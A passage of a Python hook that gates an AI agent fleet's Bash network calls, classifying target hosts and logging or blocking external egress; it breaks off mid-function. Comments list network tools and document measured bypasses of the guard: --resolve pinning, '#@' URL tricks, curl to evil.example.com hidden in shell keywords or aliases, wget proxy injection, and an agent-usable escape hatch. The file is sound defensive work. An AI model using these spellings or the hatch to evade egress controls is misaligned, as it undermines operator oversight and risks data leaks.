#!/usr/bin/env python3
"""PreToolUse hook: judge a Bash call's ACTUAL NETWORK TARGET, interpreter-agnostic.

WHY NOT settings.permissions.deny (card f6db6978, measured on a real Claude Code 2.1.263 binary,
four probes with two controls). A `Bash(curl *https://*)` deny rule matches the WHOLE command
string, so it cannot tell the curl's target apart from any `https://` substring that merely rides
along in the payload. Every internal write path of this fleet -- memory, kanban comment,
inter-agent message, daily log -- is a curl to localhost:3420 that routinely carries a link in its
JSON body, so all of them would be denied. Measured: both the single- and double-quoted payload
spellings are denied, and the deny is evaluated BEFORE --dangerously-skip-permissions.

WHY NOT A CURL-SHAPED HOOK EITHER (Cybered's finding on the same gate). A guard that only parses
`curl`/`wget` ships with four other doors open: `python3 -c urllib`, `node -e fetch`, `perl -e LWP`,
`bash /dev/tcp`. A document claiming "egress gated" next to that guard would close one door and
silently leave four -- worse than no guard, because it buys false confidence. So the unit of
analysis here is NETWORK INTENT plus TARGET, for any interpreter, not a command name.

THE CORPUS THIS IS BUILT ON (card 854182c7, comment 2928; 12,675 session transcripts,
2,928,984 Bash commands -- the DB's tool_call_log could not answer the question because
input_summary is silently truncated at 200 characters, which lands right on the target URL).

  network-intent commands        874,205   (~30% of all Bash calls)
  ... localhost ONLY             845,777   (96.7% of those)
  ... literal external target     21,033   (2.4%)
  stdin-header idiom (-H @-)     632,912   (the fleet's dominant spelling)
  interpreter, NO network marker 551,816
  curl/wget with no literal URL     6,885 -> 3,165 of them WRITE A FILE, 555 are real
                                             variable-target invocations

Three numbers drove three design decisions, and each is load-bearing:

1. 845,777 localhost calls mean a localhost-detection bug is not a theoretical risk. At a 1% error
   rate it silently kills ~8,458 legitimate internal calls -- over the very channel the failure
   would have to be reported on. Hence log-only by default (see MODES) and hence the -H @- idiom
   being the first thing the parser gets right: the header value is CONSUMED by -H, so it can
   never be mistaken for the target.

2. 551,816 interpreter calls with no network marker mean FAIL-CLOSED MUST NOT KEY ON "INTERPRETER"
   (verdict 5a). An interpreter one-liner that shows no network API is not in scope at all and is
   never examined for a target. Only demonstrated network intent puts a command in scope.

3. 3,165 of the 6,885 "no literal URL" curls are heredocs that WRITE a curl line into a file. That
   is the same payload-vs-target confusion as the settings.deny failure, and my own first pass
   over this corpus fell into it too, overcounting by 12x. Hence verdict 5b: heredoc bodies are
   stripped as the FIRST classification step, before anything looks for a command, and per-segment
   dispatch is by COMMAND NAME so an `echo`/`cat` segment is never a network call no matter what
   text it carries.

SCOPE, STATED SO THIS DOCUMENT CANNOT OVERCLAIM (verdict point 4). Covered: the Bash tool's
`curl`/`wget`/`nc`/`ncat`/`netcat`/`telnet`/`socat`, inline interpreter one-liners
(`python3 -c`, `node -e`, `perl -e`, `ruby -e`, `php -r`, `deno`/`bun eval`) that name a network
API, and `/dev/tcp` + `/dev/udp`. NOT covered, deliberately and by name:

  * ssh, scp, rsync, git, npm/pnpm/yarn, pip, docker, apt -- all of them reach the network and
    none of them is gated here. They have their own controls or none at all.
  * an interpreter running a FILE (`python3 script.py`): the code is not in the command string, so
    there is nothing to analyse. This guard sees command lines, not programs.
  * anything outside the Bash tool (WebFetch and the MCP fetch tools are gated separately by
    scripts/hooks/egress-gate.mjs, which in turn does NOT cover Bash -- the two are disjoint).

FAIL-CLOSED IS A COST-RAISING MEASURE, NOT A PROVABLE GUARANTEE (verdict point 5). When a command
has demonstrated network intent but its target cannot be resolved -- the URL is in a variable, is
base64-decoded, is piped in, is read from a config file -- this guard refuses it rather than
guessing. That raises the cost of hiding an external target behind an indirection; it does not
make it impossible. A determined caller can still reach the network through any of the uncovered
channels listed above. Anyone reading a "blocked" line here should read it as "this shape now
costs an extra step", not as "egress is closed".

MODES (verdict point 3: kill switch AND a log-only grace period BEFORE enforcement).

  BASH_EGRESS_GUARD unset  -> "log": nothing is ever blocked; would-be blocks are appended to
                              store/bash-egress.log for review. THIS IS THE SHIPPING DEFAULT.
  BASH_EGRESS_GUARD=enforce-> blocks. Flip this on only after the log has been read and the
                              false-positive count on real fleet traffic is known.
  BASH_EGRESS_GUARD=off    -> kill switch: the guard returns immediately, touching nothing.
  BASH_EGRESS_ALLOW=1      -> per simple command, greppable one-off (same shape as the sibling
                              guards). Naming it elsewhere on the line does not cover THIS command.

CARD 18055f83 (Peti approval 2026-10-09, Telegram 10704): the dashboard operator flag
BASH_EGRESS_ENFORCE_FLEET (read by src/web/agent-scaffold.ts, NOT by this script) decides whether
"enforce" gets baked into the command this fleet actually registers for every agent. This script
itself never defaults to enforce on its own -- it still falls back to "log" on anything it does not
recognise (see main()) -- the flag only controls what the GENERATED settings.json command contains.
Unsetting the flag and letting the next boot/backfill run reverts the whole fleet to log-only.
Once "enforce" is baked into an agent's registered command, that agent's OWN Bash-tool command
text cannot override MODE_ENV back to log/off -- the assignment governs the hook's own subprocess,
which is spawned by Claude Code itself, not by anything in the agent's command line. The one
bypass still available to the agent inline is BASH_EGRESS_ALLOW=1 <command> (parsed from the
command TEXT, not the environment, see ALLOW_ENV below) for a single legitimate call; a durable
per-agent exception is an operator editing that agent's settings.json directly.

CARD 18055f83 FOLLOW-UP (RedHat NO-GO, comment 13312, HIGH-1): every use of the ALLOW_ENV hatch is
now its OWN log line (mode/agent/target, see log_finding's `hatch` field below), in log mode AND
enforce mode alike -- previously a hatch-marked segment returned from analyse_segment() before
anything was appended anywhere, so a hijacked agent could use the hatch leaving zero trace. The
block message (see _message()) also no longer names ALLOW_ENV or the MODE_ENV=off kill switch: the
only escape it advertises to whatever is reading its stderr is the versioned allowlist file, an
operator-only path. Neither change makes the hatch itself refuse to work -- it still allows the
call it is used on -- it only ensures using it is visible and is not discoverable from the refusal
text itself.

THE ALLOWLIST IS A FILE, NOT CODE (verdict point 2): store/bash-egress-allowlist.json, versioned,
re-read on every invocation, so an operator grant needs no restart and no deploy. A missing or
malformed file falls back to the built-in localhost rules only -- it never widens what is allowed.

EXCEPTION BOUNDARY (verdict point 6). An analysis error on ONE segment makes that segment
unresolved, which is fail-closed for its own command in enforce mode -- and nothing else. The hook
itself never raises out of main(): a guard that throws would wedge the PreToolUse pipeline for
every tool call in the fleet, which is a strictly worse outcome than any single missed egress. The
one place that deliberately exits 0 is an unreadable hook ENVELOPE (bad JSON on stdin, no
tool_name): at that point we do not know we are looking at a Bash call at all, and refusing an
unknown tool call is not fail-closed, it is just broken.

CARD 4ed64b20 (RedHat delta MEDIUM on 18055f83, comment 13365): a shell function or alias DEFINED
and CALLED in the SAME command string used to hide a network command from every check above --
`f(){ curl -s "$1"; }; f https://x` and `alias c=curl; c -s https://x` both measured rc=0 with ZERO
log lines, because the call site uses the NAME (`f`/`c`), never the word `curl` itself. Fixed as
its own indirection axis (_looks_network_capable): a function body or alias value that names a
network-capable command makes the DEFINITION a finding on its own, regardless of what literal
argument the call site supplies later. STATED LIMIT, not closed: a function/alias DEFINED in an
EARLIER Bash tool call and used in a LATER one is invisible to this or any per-call text check --
there is no shell state carried between hook invocations to inspect. Durable protection against
that shape is a network-level control (per-agent egress firewall or proxy), not a smarter parser;
see docs/bash-egress-guard.md for the same scope statement.
"""
import json
import os
import re
import sys
import time
from pathlib import Path

# Card 18055f83: the log's "agent" field was always "" because MARVEEN_AGENT_ID/CLAUDE_AGENT_ID
# were never actually set in the calling chain. Reuse the message ledger's resolver
# (ledger_lib.agent_id_from_payload, scripts/hooks/ledger_lib.py) instead of inventing a second
# one -- it already carries the LEDGERCWD828 lesson (cwd is mutable within a session; transcript
# path is the session-stable anchor, env var is an explicit override, cwd is last resort). Same
# directory, so this import needs no sys.path surgery when run as `python3 bash-egress-guard.py`.
sys.path.insert(0, str(Path(__file__).resolve().parent))
try:
    import ledger_lib  # type: ignore
except Exception:
    ledger_lib = None
# Card c1dee01d (Beacon redaction-corpus diff, delta round): the secret pattern LIST now lives in
# secret_redact_lib.py, shared with activity_memory_capture.py, so the two redactors cannot drift
# apart on which shapes they catch (CYBERED NO-GO 43854 F-2).
import secret_redact_lib  # type: ignore

MODE_ENV = "BASH_EGRESS_GUARD"
ALLOW_ENV = "BASH_EGRESS_ALLOW"

REPO_ROOT = Path(__file__).resolve().parents[2]
# Read from the tree this script LIVES in, not the caller's cwd: the hook command registered in
# every agent's settings.json points at the main clone's copy, so the main clone's allowlist is the
# one that governs. A worktree copy of this file would read its own -- which is correct for anyone
# testing a change, and is why the selftest can point both at a fixture.
ALLOWLIST_PATH = REPO_ROOT / "store" / "bash-egress-allowlist.json"
LOG_PATH = REPO_ROOT / "store" / "bash-egress.log"

# A word whose value this guard cannot know: $VAR, ${...}, $(...), `...`, and anything an analysis
# error made unreadable. Its presence in a TARGET position is what fail-closed keys on.
#
# THE PLACEHOLDER MUST NOT CONTAIN A URL DELIMITER. It used to be "\x00?\x00", and the moment the
# authority split started honouring `?` (the RFC 3986 fix below), that `?` cut the placeholder in
# half: `curl "$(build-url)"` stopped being recognised as unresolvable and went from BLOCK to
# allow. The two existing substitution cases in the selftest caught it; a fix that closes one hole
# while opening another is the failure mode this guard's own history is made of.
UNRESOLVED = "\x00SUBST\x00"

# ---------------------------------------------------------------------------------------------
# Step 0: heredoc bodies. FIRST, before anything looks for a command (verdict 5b).
#
# `cat > setup.sh <<'EOF' ... curl https://example.com ... EOF` writes a file. It is not a network
# call, and 3,165 commands in the corpus have exactly this shape. Stripping the body here means no
# later stage can mistake the written text for an executed command -- the distinction is structural
# rather than a filter applied afterwards, which is the form the same mistake kept defeating.
_HEREDOC_RX = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1.*?^\s*\2\s*$", re.S | re.M)
# An UNTERMINATED heredoc (the body runs to the end of the string) still writes a file; without
# this the trailing text falls through to the scanner as if it were commands.
_HEREDOC_OPEN_RX = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1.*\Z", re.S)


def strip_heredoc_bodies(cmd):
    """Remove the whole heredoc -- operator, delimiter and body.

    The replacement is a SPACE, not a placeholder word. A placeholder left a bare token sitting in
    the operand list of `curl -d @- <<'EOF' ... EOF`, where it was read as a hostname: 4,725
    corpus invocations blocked on a target this function had invented. A heredoc is stdin data; it
    has no bearing on where the command connects, so the right amount of it to leave behind is
    none.
    """
    out = _HEREDOC_RX.sub(" ", cmd)
    return _HEREDOC_OPEN_RX.sub(" ", out)


# ---------------------------------------------------------------------------------------------
# Step 1: tokenize into simple commands, keeping quoted text (the target usually LIVES in quotes).
#
# This is where this guard parts company with cd-chain-guard.py, which blanks quoted literals
# wholesale: `curl -s 'http://localhost:3420/api/x'` would lose the very thing being judged. So
# quotes are REMOVED and their contents kept, while expansions inside them still mark the word
# unresolved.

class Word:
    __slots__ = ("text", "unresolved", "redirect", "quoted")

    def __init__(self, text, unresolved, redirect, quoted):
        self.text = text
        self.unresolved = unresolved
        self.redirect = redirect
        self.quoted = quoted

    def __repr__(self):  # pragma: no cover - debugging aid
        return f"Word({self.text!r}, unresolved={self.unresolved}, redirect={self.redirect})"


def _read_double_quoted(cmd, i, nested):
    """Contents of a double-quoted span starting at cmd[i] == '"'. Returns (text, end, unresolved)."""
    out = []
    unresolved = False
    n = len(cmd)
    i += 1
    while i < n:
        c = cmd[i]
        if c == "\\" and i + 1 < n:
            out.append(cmd[i + 1])
            i += 2
        elif c == '"':
            i += 1
            break
        elif c == "$" and i + 1 < n and cmd[i + 1] == "(":
            end = _close_paren(cmd, i + 2)
            nested.append(cmd[i + 2:max(i + 2, end - 1)])
            out.append(UNRESOLVED)
            unresolved = True
            i = end
        elif c == "`":
            j = cmd.find("`", i + 1)
            nested.append(cmd[i + 1:j] if j >= 0 else cmd[i + 1:])
            out.append(UNRESOLVED)
            unresolved = True
            i = n if j < 0 else j + 1
        elif c == "$":
            j, txt = _read_expansion(cmd, i)
            out.append(txt)
            unresolved = True
            i = j
        else:
            out.append(c)
            i += 1
    return "".join(out), i, unresolved


def _read_expansion(cmd, i):
    """A `$VAR` or `${...}` starting at cmd[i] == '$'. Returns (end, placeholder)."""
    n = len(cmd)
    j = i + 1
    if j < n and cmd[j] == "{":
        depth = 1
        j += 1
        while j < n and depth:
            if cmd[j] == "{":
                depth += 1
            elif cmd[j] == "}":
                depth -= 1
            j += 1
        return j, UNRESOLVED
    while j < n and (cmd[j].isalnum() or cmd[j] == "_"):
        j += 1
    if j == i + 1:  # a lone `$`, not an expansion
        return i + 1, "$"
    return j, UNRESOLVED


def _close_paren(cmd, k):
    """Index just past the `)` closing a `$(` whose body starts at k, or len(cmd).

    Quoted spans are stepped over rather than counted -- a `)` inside quotes is literal text to
    bash, and counting it would close the substitution early, truncating exactly the text we are
    trying to read.
    """
    depth, n = 1, len(cmd)
    while k < n:
        c = cmd[k]
        if c == "\\":
            k += 2
        elif c == "'":
            j = cmd.find("'", k + 1)
            k = n if j < 0 else j + 1
        elif c == '"':
            j = k + 1
            while j < n and cmd[j] != '"':
                j += 2 if cmd[j] == "\\" else 1
            k = n if j >= n else j + 1
        elif c == "(":
            depth += 1
            k += 1
        elif c == ")":
            depth -= 1
            if depth == 0:
                return k + 1
            k += 1
        else:
            k += 1
    return n


_SEPARATORS = ";\n|&()"


def tokenize(cmd):
    """(segments, nested_command_strings).

    A segment is a list of Words making up one simple command. Command substitutions are NOT
    inlined: their text is handed back separately so the caller can scan it as its own command
    string -- `curl "$(build-url)"` is both an unresolved target AND, potentially, a command with
    its own network intent.
    """
    # A backslash-newline is a LINE CONTINUATION: bash removes it and joins the two halves into
    # one command. Treating the newline as a literal character (which is what the escape branch
    # below would otherwise do) glued a newline into the middle of a word and scrambled every
    # multi-line curl in the fleet's own idiom -- measured on the corpus, not reasoned about.
    cmd = cmd.replace("\\\n", "")
    segments = []
    nested = []
    seg = []
    buf = []
    has_word = False
    unresolved = False
    quoted = False
    next_is_redirect = False
    i, n = 0, len(cmd)

    def flush_word():
        nonlocal buf, has_word, unresolved, quoted, next_is_redirect
        if has_word:
            seg.append(Word("".join(buf), unresolved, next_is_redirect, quoted))
            next_is_redirect = False
        buf = []
        has_word = False
        unresolved = False
        quoted = False

    def flush_seg():
        nonlocal seg, next_is_redirect
        flush_word()
        if seg:
            segments.append(seg)
        seg = []
        next_is_redirect = False

    while i < n:
        c = cmd[i]
        if c == "\\" and i + 1 < n:
            buf.append(cmd[i + 1])
            has_word = True
            i += 2
            continue
        if c == "'":
            j = cmd.find("'", i + 1)
            buf.append(cmd[i + 1:j] if j >= 0 else cmd[i + 1:])
            has_word = True
            quoted = True
            i = n if j < 0 else j + 1
            continue
        if c == '"':
            text, i, unres = _read_double_quoted(cmd, i, nested)
            buf.append(text)
            has_word = True
            quoted = True
            unresolved = unresolved or unres
            continue
        if c == "$" and i + 1 < n and cmd[i + 1] == "(":
            end = _close_paren(cmd, i + 2)
            nested.append(cmd[i + 2:max(i + 2, end - 1)])
            buf.append(UNRESOLVED)
            has_word = True
            unresolved = True
            i = end
            continue
        if c == "`":
            j = cmd.find("`", i + 1)
            nested.append(cmd[i + 1:j] if j >= 0 else cmd[i + 1:])
            buf.append(UNRESOLVED)
            has_word = True
            unresolved = True
            i = n if j < 0 else j + 1
            continue
        if c == "$":
            j, txt = _read_expansion(cmd, i)
            buf.append(txt)
            has_word = True
            if txt is UNRESOLVED or txt == UNRESOLVED:
                unresolved = True
            i = j
            continue
        if c in "<>":
            # The redirect OPERATOR ends the current word; the word AFTER it is the redirect
            # target. Kept rather than dropped, because `exec 3<>/dev/tcp/host/port` puts a real
            # network target in exactly that position -- but flagged, so `curl http://x > out.html`
            # cannot read `out.html` as a second target.
            #
            # A bare FILE DESCRIPTOR in front of the operator (`2>/dev/null`, `1>&2`) belongs to
            # the redirect, not to the command. Measured cost of not knowing that: the digit `2`
            # was read as a bare hostname and became the single largest false positive in the
            # corpus, 21,015 invocations -- every `curl ... 2>/dev/null` in the fleet.
            if has_word and not quoted and "".join(buf).isdigit():
                buf = []
                has_word = False
            flush_word()
            next_is_redirect = True
            i += 1
            while i < n and cmd[i] in "<>&":
                i += 1
            continue
        if c in _SEPARATORS:
            flush_seg()
            i += 1
            continue
        if c.isspace():
            flush_word()
            i += 1
            continue
        buf.append(c)
        has_word = True
        i += 1

    flush_seg()
    return segments, nested


# ---------------------------------------------------------------------------------------------
# Step 2: what kind of command is this segment?

_ASSIGN_RX = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
# Wrappers that carry the real command as their own arguments.
_WRAPPERS = {"sudo", "time", "command", "nohup", "nice", "ionice", "env", "stdbuf", "timeout"}
# Shell reserved words (upstream 59e6b839's "curl in do/then/else was never recognised" lesson,
# adapted to this file's own tokenizer: `;`/`\n`/`|`/`&`/`(`/`)` are segment separators, but a
# keyword like `then`/`do`/`else` is just an ordinary word to this tokenizer, so
# `if x; then curl http://evil; fi` put "then" where _command_name expected the command and
# `curl` was never examined. Measured: BASH_EGRESS_GUARD=enforce let both
# `if true; then curl -s http://evil.example.com; fi` and
# `for i in 1 2 3; do curl -s http://evil.example.com; done` through with exit 0, zero log lines.
# These carry no operands of their own, so skipping them (unlike _WRAPPERS) never needs to also
# skip trailing flags. `{`/`}` are DELIBERATELY NOT here: a function/alias body's brace-grouping
# is already handled by the dedicated _find_function_bodies/_looks_network_capable path below,
# which checks the hatch across the WHOLE command's segments; making "{" skippable here made the
# brace-grouped body ALSO match as an ordinary segment, generating a second, non-hatch-aware
# finding for the same curl (selftest regression: the hatch no longer covered
# `f(){ curl -s "$1"; }; f https://evil...`).
_SHELL_KEYWORDS = {"if", "then", "elif", "else", "fi", "do", "done", "while", "until",
                    "case", "esac", "in", "select", "!"}
_DURATION_RX = re.compile(r"^\d+(?:\.\d+)?[smhd]?$")

DIRECT_NET = {"curl", "wget", "nc", "ncat", "netcat", "telnet", "socat"}
# socat is NOT in the measured corpus. It is here anyway because it is the same primitive as nc,
# and the failure this card exists to prevent is precisely a control that names three doors out of
# four while the documentation claims the room is sealed. Naming it costs nothing: the fleet does
# not use it, so it cannot produce a false positive on real traffic.

# Inline-script flags PER FAMILY. Sharing one set across families was wrong in both directions:
# `-r` is ruby's `require` but bash's `restricted`, `-p`/`-n` are perl loop wrappers but mean other
# things elsewhere. An interpreter invoked WITHOUT its inline flag is running a FILE, which is out
# of scope (see the module docstring): the code is not in the command string, so there is nothing
# to analyse.
SHELLS = {"bash", "sh", "zsh", "ksh", "dash"}
_INLINE_FLAGS_BY_FAMILY = {
    "bash": {"-c"}, "sh": {"-c"}, "zsh": {"-c"}, "ksh": {"-c"}, "dash": {"-c"},
    "python": {"-c"}, "python2": {"-c"}, "python3": {"-c"},
    "node": {"-e", "--eval", "-p", "--print"}, "nodejs": {"-e", "--eval", "-p", "--print"},
    "bun": {"-e", "--eval"}, "deno": {"eval"},
    "perl": {"-e", "-E"}, "ruby": {"-e"}, "php": {"-r"},
}
INTERPRETERS = set(_INLINE_FLAGS_BY_FAMILY)

# Card 284b44c4 (Cybered, 854182c7 2nd round): `perl -MLWP::Simple -e 'getprint($ARGV[0])'` passed
# because marker-scanning only ever looked at the `-e` body. `-MLWP::Simple`/`-mLWP::Simple` load the
# module in a SEPARATE word (the name is glued directly to the flag, no space), which never entered
# the text that `_has_net_marker` inspects -- the module name naming the network capability sat right
# next to the network call and was never read. Perl-specific: no other family's inline-eval flag has
# this shape.
_MODULE_FLAG_PREFIXES_BY_FAMILY = {"perl": ("-M", "-m")}

# Network APIs, by language. A URL LITERAL IS DELIBERATELY NOT ON THIS LIST: a URL inside an
# interpreter one-liner is as likely to be a payload as a target, and treating it as intent would
# re-import the exact payload-vs-target confusion this guard exists to end.
_NET_MARKERS = (
    # python. `urllib.request`, NOT bare `urllib`: `urllib.parse`/`urlencode` are pure string
    # operations with no socket anywhere near them, and matching the package name flagged 225
    # corpus invocations that never touch the network -- fail-closed noise with nothing to be
    # closed against, which is exactly what verdict 5a forbids.
    "urllib.request", "requests", "http.client", "httplib", "httpx", "aiohttp", "urlopen",
    "socket.", "socket(", "create_connection", "ftplib", "smtplib", "telnetlib", "pycurl",
    # node
    "fetch(", "https.get", "https.request", "http.get", "http.request", "net.connect",
    "net.createconnection", "axios", "node-fetch", "undici", "xmlhttprequest", "websocket",
    "require('http", 'require("http', "require('net", 'require("net',
    "require('https", 'require("https',
    # perl
    "lwp", "http::tiny", "io::socket", "net::http", "net::ftp",
    # ruby
    "net::http", "open-uri", "uri.open", "tcpsocket", "tcpsocket.new",
    # php
    "file_get_contents", "curl_init", "fsockopen", "stream_socket_client",
)
_DEV_NET_RX = re.compile(r"/dev/(?:tcp|udp)/([^/\s]+)/(\S+)")


def _command_name(seg):
    """(name, index of the name word) after skipping assignments and wrappers, or (None, -1)."""
    i = 0
    while i < len(seg):
        w = seg[i]
        if w.redirect:
            i += 1
            continue
        t = w.text
        if _ASSIGN_RX.match(t):
            i += 1
            continue
        name = os.path.basename(t.strip())
        if t in _SHELL_KEYWORDS:
            i += 1
            continue
        if name in _WRAPPERS:
            i += 1
            # `env`/`timeout`/`nice` may be followed by their own options AND by a bare numeric
            # operand -- `timeout 30 curl ...`, `nice -n 5 curl ...`. Skipping only the options
            # left the duration `30` standing where the command name should be, so the curl behind
            # it was never examined (caught by the selftest, not by reading the code).
            while i < len(seg) and (seg[i].text.startswith("-") or _DURATION_RX.match(seg[i].text)):
                i += 1
            continue
        return name, i
    return None, -1


def _has_allow_hatch(seg):
    return any(w.text == f"{ALLOW_ENV}=1" for w in seg)


# ---------------------------------------------------------------------------------------------
# Step 3: targets.
#
# The option tables below are the payload-vs-target boundary made explicit. Everything listed here
# carries DATA (a header, a body, a file, a credential), so its value can never be the target --
# which is what makes the 632,912-occurrence `-H @-` idiom safe to parse, and is precisely the
# distinction a whole-command-string pattern cannot draw.
_CURL_VALUE_FLAGS = {
    "-H", "--header", "-d", "--data", "--data-raw", "--data-binary", "--data-urlencode",
    "--data-ascii", "-F", "--form", "--form-string", "-o", "--output", "-T", "--upload-file",
    "-X", "--request", "-A", "--user-agent", "-b", "--cookie", "-c", "--cookie-jar",
    "-e", "--referer", "-u", "--user", "-K", "--config", "--url-query", "-w", "--write-out",
    "--max-time", "-m", "--connect-timeout", "--retry", "--retry-delay", "--retry-max-time",
    "--cert", "--key", "--cacert", "--capath", "--proxy-user", "--oauth2-bearer",
    "--unix-socket", "--abstract-unix-socket", "--interface",
    "--output-dir", "--create-file-mode", "--expect100-timeout", "--limit-rate", "--range", "-r",
}
_CURL_TARGET_FLAGS = {"--url", "--proxy", "-x", "--socks5", "--socks5-hostname", "--socks4"}
# THE ONE AXIS ALL THREE GATE FINDINGS SHARE (Cybersec, comment 2959 + msg 1724; QA, same round):
# "the connection's actual destination differs from what the URL text says". Everything in this set
# moves the destination somewhere the URL cannot show, so the URL stops being evidence and the
# command is UNRESOLVED -- fail-closed, the same answer as a target hidden in a variable.
#
#   -K/--config       reads URLs from a file this guard cannot see
#   --resolve         pins host:port to an arbitrary IP: `--resolve api.github.com:443:203.0.113.99`
#                     keeps an allowlisted hostname in the URL while the TCP connection goes to
#                     203.0.113.99. It used to sit in the "carries data" table, which consumed it
#                     quietly -- worse than not knowing the flag, because it looked handled.
#   --connect-to      the same redirection in a different spelling
#   --dns-servers,    move name resolution itself, so the hostname no longer decides the peer.
#   --doh-url         NOT measured in the corpus (neither is --connect-to); they are here because
#                     they are the same axis, and a control that names two doors of four while the
#                     documentation claims the room is sealed is the failure this card exists for.
#
# `--proxy`/`-x`/`--socks*` belong to the same axis but get a STRONGER answer: they are treated as
# targets in their own right and judged against the allowlist, because a proxy IS the host the
# connection goes to and it is named right there on the line.
_CURL_OPAQUE_FLAGS = {"-K", "--config", "--resolve", "--connect-to", "--dns-servers", "--doh-url"}

_WGET_VALUE_FLAGS = {
    "-O", "--output-document", "-o", "--output-file", "-P", "--directory-prefix",
    "--header", "--post-data", "--post-file", "--body-data", "--body-file", "--user",
    "--password", "--user-agent", "-U", "--referer", "--load-cookies", "--save-cookies",
    "-T", "--timeout", "-t", "--tries", "--limit-rate", "--ca-certificate", "--certificate",
    "--private-key",
}
_WGET_TARGET_FLAGS = {"--input-file", "-i"}
# Same axis as _CURL_OPAQUE_FLAGS. `--input-file` supplies URLs the guard cannot see; `-e/--execute`
# injects a wgetrc directive, and `-e http_proxy=http://evil:8080` sends the whole transfer through
# a host the URL never mentions. QA flagged this one as untried rather than broken; it is the same
# defect as --resolve in wget's spelling, so it is closed in the same round instead of waiting for
# someone to prove it separately.
_WGET_OPAQUE_FLAGS = {"--input-file", "-i", "-e", "--execute"}

_URL_RX = re.compile(r"^[A-Za-z][A-Za-z0-9+.\-]*://")
# RFC 3986: the authority ends at the FIRST of `/`, `?` or `#`. Splitting on `/` alone was a
# blocking Cybersec finding (card 854182c7, comment 2959) and it inverted the verdict, not merely
# widened it: in `http://evil.example.org#@api.github.com/` the authority is `evil.example.org`
# and everything after `#` is a fragment curl never even sends -- but the `/`-only split handed
# `evil.example.org#@api.github.com` to the userinfo rsplit, which read the FRAGMENT as the host
# and called it allowlisted. The `#@localhost/` spelling was worse: classified LOCAL, so in
# log-only mode it left no trace at all. Reproduced on all six spellings before fixing.
_AUTHORITY_END_RX = re.compile(r"[/?#]")
# A bare operand curl would treat as a host: `curl localhost:3420/api/x`, `curl example.com`.
# Applied to the AUTHORITY, not to the whole word, for the same reason: anchoring the tail to
# `(?:/|$)` meant `evil.example.org?@localhost` matched nothing and was skipped as "not a target
# shape" -- a second way through the same gap, and a silent one.
_BARE_HOST_RX = re.compile(r"^(?:\[[0-9A-Fa-f:]+\]|[A-Za-z0-9_.\-]+)(?::\d+)?$")

LOCAL = "local"
EXTERNAL = "external"
UNKNOWN = "unknown"
# Card 18055f83 HIGH-1: a Finding.kind for a hatch-bypassed call. Never placed in the `findings`
# list main() uses to decide blocking -- only in the parallel `hatch` list main() always logs --
# so using the hatch never changes the verdict, it only makes the use visible afterward.
HATCH = "hatch"


def _target_host(target):
    """(host, resolvable) for a candidate target word.

    RESOLVABILITY IS A PROPERTY OF THE HOST, NOT OF THE WHOLE WORD. This was the single largest
    false positive in the corpus run: 62,445 invocations of the fleet's own idiom

        curl -H @- -s "http://localhost:3420/api/kanban/$id/comments"

    where the target host is a LITERAL localhost and only the PATH carries a variable. Marking the
    whole word unresolved refused every one of them -- on the channel the refusal would have to be
    reported over. The host is what this guard judges, so the host is what has to be known.

    Returns (None, True) for a word that is not a target shape at all, so a stray operand is
    skipped rather than guessed at.
    """
    t = target.strip()
    if not t:
        return None, True
    if _URL_RX.match(t):
        rest = t.split("://", 1)[1]
    else:
        authority = _AUTHORITY_END_RX.split(t, maxsplit=1)[0]
        if not (UNRESOLVED in authority or _BARE_HOST_RX.match(authority)):
            return None, True  # not a target shape
        rest = t
    hostpart = _AUTHORITY_END_RX.split(rest, maxsplit=1)[0]
    if "@" in hostpart:  # user:pass@host -- and ONLY within the authority, never across a ?/#
        hostpart = hostpart.rsplit("@", 1)[1]
    if UNRESOLVED in hostpart:
        return None, False
    if hostpart.startswith("["):
        end = hostpart.find("]")
        return (hostpart[1:end].lower() if end > 0 else None), True
    h = hostpart.split(":", 1)[0]
    return (h.lower() or None), True


def _host_of(target):
    """Hostname only, for callers that have already established the word is resolvable."""
    return _target_host(target)[0]


_LOCAL_NAMES = {"localhost", "localhost.localdomain", "ip6-localhost", "ip6-loopback", ""}
_IPV4_RX = re.compile(r"^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$")


def is_local_host(host):
    if host is None:
        return False
    h = host.lower().rstrip(".")
    if h in _LOCAL_NAMES:
        return True
    if h in ("::1", "0:0:0:0:0:0:0:1", "::ffff:127.0.0.1"):
        return True
    m = _IPV4_RX.match(h)
    if m:
        octets = [int(x) for x in m.groups()]
        if any(o > 255 for o in octets):
            return False
        # 127.0.0.0/8 is loopback. 0.0.0.0 as a CONNECT target resolves to loopback on Linux, and
        # it is what a bound-everywhere service is often probed as, so it counts as local here.
        return octets[0] == 127 or octets == [0, 0, 0, 0]
    return False


def classify_host(host, allowed):
    if host is None:
        return UNKNOWN
    if is_local_host(host):
        return LOCAL
    h = host.rstrip(".").lower()
    for entry in allowed:
        e = entry.strip().lower().lstrip("*").lstrip(".")
        if not e:
            continue
        if h == e or h.endswith("." + e):
            return EXTERNAL
    return None  # a real, resolved, NOT-allowed external host


def load_allowlist(path=None):
    """Hostnames an operator has granted. A missing or malformed file yields an EMPTY list.

    Fail-open on the FILE, fail-safe on the DECISION: losing the file never widens what is allowed,
    it only removes grants, so the worst case is a noisy log (or, under enforce, a refusal) rather
    than silent permission.
    """
    p = Path(path) if path else ALLOWLIST_PATH
    try:
        data = json.loads(p.read_text(encoding="utf-8"))
    except Exception:
        return []
    hosts = data.get("hosts") if isinstance(data, dict) else None
    if not isinstance(hosts, list):
        return []
    return [h for h in hosts if isinstance(h, str) and h.strip()]


def _operands_after(words, start, value_flags, target_flags, opaque_flags):
    """(targets, opaque) for a curl/wget-style argument list."""
    targets = []
    opaque = False
    i = start
    n = len(words)
    while i < n:
        w = words[i]
        if w.redirect:
            i += 1
            continue
        t = w.text
        if t.startswith("-") and t != "-":
            base = t.split("=", 1)[0]
            if base in opaque_flags:
                opaque = True
                i += 2 if "=" not in t else 1
                continue
            if base in target_flags:
                if "=" in t:
                    targets.append(Word(t.split("=", 1)[1], w.unresolved, False, w.quoted))
                elif i + 1 < n:
                    targets.append(words[i + 1])
                    i += 1
                i += 1
                continue
            if base in value_flags:
                if "=" not in t:
                    i += 1  # its value is DATA, never a target
                i += 1
                continue
            # A short-option cluster (`-sS`, `-fsSL`) carries no value here.
            i += 1
            continue
        if t == "-":
            i += 1  # stdout/stdin placeholder, not a host
            continue
        targets.append(w)
        i += 1
    return targets, opaque


def _interpreter_script(words, start, name):
